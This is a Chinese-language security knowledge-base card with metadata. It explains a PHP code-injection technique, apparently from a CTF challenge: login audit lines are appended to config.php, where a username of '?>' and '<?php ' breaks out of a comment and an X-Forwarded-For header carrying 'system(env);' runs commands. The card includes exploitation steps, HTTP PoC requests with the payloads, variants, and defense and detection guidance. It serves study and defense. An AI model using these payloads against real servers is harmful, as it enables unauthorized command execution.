---
id: web-php-rce-log-append-comment-tag-escape
title: PHP 审计日志追加写入自身源码：用户名里 ?> 在 // 注释内结束 PHP 模式，再用 <?php 重开标签执行代码
type: scenario
domain: web
path: web/php/rce
technique: php-log-append-comment-close-tag-reopen-code-injection
tags:
- php
- rce
- code-injection
- file-write
- log
- comment-escape
- x-forwarded-for
- session
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1175
  verified_at: '2026-12-13T17:36:33+08:00'
  notes: 已对照原文与截图核对：home.php 追加写 config.php、edit.php base64 用户名注入 ?> 与 <?php、XFF system(env) 及 config.php 回显环境变量 flag 均一致；PHP 7.3.24 行为与单行注释 ?> 闭合语义已注明。
url: /docs/web/php/rce/web-php-rce-log-append-comment-tag-escape/
draft: false
kb_aliases:
- 日志写回 PHP 源码
- 登录日志 getshell
- config.php 追加注入
- 单行注释 ?> 闭合
- 注释内结束 PHP 模式
- X-Forwarded-For 写马
- 用户名注入 PHP 标签
---

## 一句话结论

当 PHP 应用把每次登录的审计行（形如 `//时间,用户名 IP`）以追加方式写回自己的 `.php` 源码文件、且该文件随后会被 include 或可被访问时，PHP 的单行注释 `//` 会被其中的 `?>` 提前终止并退出 PHP 模式；若用户名未过滤、IP 字段只过滤了 `?|php|:`，就可以在用户名里放 `?>` 与 `<?php ` 重开标签，把 IP 字段里的 `system(env);` 变成真正执行的代码，访问该文件即触发命令执行。

## 原理

- **单行注释的边界**：PHP 的 `//` 注释到行尾或到 `?>` 为止，二者取先到者；`?>` 出现在 `//` 注释里同样会结束注释并退出 PHP 模式，其后的文本按 HTML 输出。
- **追加行本应是纯注释**：应用把 `"//登陆时间$time,$username $p"`（`$p` 来自 `X-Forwarded-For` 或 `REMOTE_ADDR`）追加到 `config.php`，正常登录只会多一行注释，不会执行。
- **用户名闭合注释**：用户名来自会话，写日志前只做了 `str_replace("\n","",...)`。把用户名设为 `?>` + 换行 + `<?php `（换行会被删除，等价于 `?><?php `）后，写入行为 `//登陆时间<time>,?><?php  <IP 内容>`：`?>` 结束注释与 PHP 模式，`<?php` 重新进入 PHP 模式。
- **IP 字段承载代码**：`$p` 的过滤是 `preg_match("/\?|php|:/i",$p)`，禁止 `?`、`php`、`:`，但不禁字母、括号、分号、引号。把标签部分放在未过滤的用户名里后，IP 只需提供不含被禁子串的代码，如 `system(env);`（`env` 在 PHP 7 作为未定义常量被当作字符串 `'env'`，执行 `env` 命令）；也可用 `system('id');`。
- **触发**：`config.php` 被 `include`（如 `default_info_auto_recovery.php` 一类自恢复逻辑）或被 Web 直接访问时，追加进去的 `system(...)` 在 PHP 上下文中执行，命令输出随页面返回；原文目标把 flag 放在环境变量中，`env` 的输出即可看到。
- **为什么成立**：漏洞不在日志内容本身，而在于「用户可控数据被写进可执行的 PHP 文件」且「注释拼接没有阻止标签闭合」；过滤只检查了 IP 字段、没有检查用户名，且只做黑名单子串匹配。

## 触发条件

- 应用存在把登录/访问审计信息（用户名、IP、UA 等）追加写入 `.php` 文件的逻辑，文件位于 Web 目录或被 include。
- 写入前未对至少一个字段做 `?`/`<`/`php` 等标签字符过滤，或过滤只覆盖部分字段。
- 写日志时换行被删除或未阻止，`?>` 与 `<?php` 可在同一行完成“退出—重入”。
- 攻击者能控制进入日志的字段（用户名、XFF、UA、Referer 等），并能访问/触发包含该 PHP 文件。

## 利用步骤

1. 登录并找到修改用户名/资料的功能；抓包确认用户名经 base64/JSON 处理后写入会话。
2. 把用户名设为 `?>` + 换行 + `<?php `（例如 UTF-8 字节的 base64 `Pz4KCjw/cGhwIA==`，解码为 `?>\n\n<?php `）；换行只是便于通过前端/JSON 处理，写日志时会被删除，最终形成 `?><?php `。
3. 带 `X-Forwarded-For: system(env);`（或 `system('id');`，引号未被过滤）访问会写日志的页面；服务端把审计行追加进 `config.php`。
4. 访问 `config.php` 或触发 include 它的入口，页面返回命令输出；在环境变量/文件中读取 flag，或进一步写入常规 webshell。
5. 若日志文件不在 Web 目录，则寻找包含它的入口（自恢复、初始化、后台加载等）。

## PoC

修改用户名（Burp 中 POST `/edit.php`，`newusername` 为 base64）：

```http
POST /edit.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

newusername=Pz4KCjw/cGhwIA==
```

带恶意 XFF 触发写日志：

```http
GET /home.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<已登录会话>
X-Forwarded-For: system(env);
```

追加后的源码示意：

```php
//登陆时间2024-06-23 03:07:48,?><?php  system(env);
```

随后访问 `/config.php`（或触发 include 的入口）即执行 `env`，输出中包含环境变量里的 flag。

- 机制已用本地 PHP 7.3.4 验证：`// ... ?>X<?php echo "Y";` 会输出 `XY`，证明 `?>` 在单行注释内结束 PHP 模式且 `<?php` 可重开；原文目标为 PHP 7.3.x，命令 `env` 依赖 PHP 7 的未定义常量转字符串行为。

## 变体与关联

- 变体：把标签放用户名、代码放 XFF；或代码放 UA/Referer 等同样进入日志的字段。若换行不被删除，可直接在单字段内完成 `?>\n<?php ...`。
- 变体：日志文件扩展名不是 `.php` 但被 `include`，同样成立；也可配合 `auto_prepend_file`/`.htaccess` 让日志文件被解析。
- 关联：[[web-php-file-inclusion-access-log-poisoning-webshell]]（把代码写进访问日志再 LFI 包含，需二次请求；本卡是日志直接写进 PHP 源码文件）、[[web-php-rce-general-log-comment-newline-waf-bypass]]（MySQL general_log 写入时的注释/换行绕过，不同 sink）。
- 边界：用户名或日志字段被完整过滤 `? < >` 与字母关键字、日志写入 `.log`/数据库、文件不可访问且不被包含、或 PHP 8（未定义常量抛错）时，需要换命令写法或本链不成立。

## 检测与防御

- 根因修复：不要把用户可控内容写入 PHP 源码文件；审计日志写数据库或独立 `.log`，并与代码目录隔离。
- 输入处理：对所有进入日志的字段统一过滤/编码 `?`、`<`、`>`、`<?`、`?>`；不要只过滤其中一个字段。
- 部署：Web 目录禁止写权限；日志目录不可被 Web 访问；文件完整性监控 `config.php` 等源码的追加修改。
- 检测：源码文件中出现含时间/用户名的 `//` 行后紧跟 `?>`、`<?php`；请求头（XFF/UA）出现 `system(`、`<?php`、`?>` 等标签/函数特征；同一账号修改用户名后立即访问源码文件或包含入口。
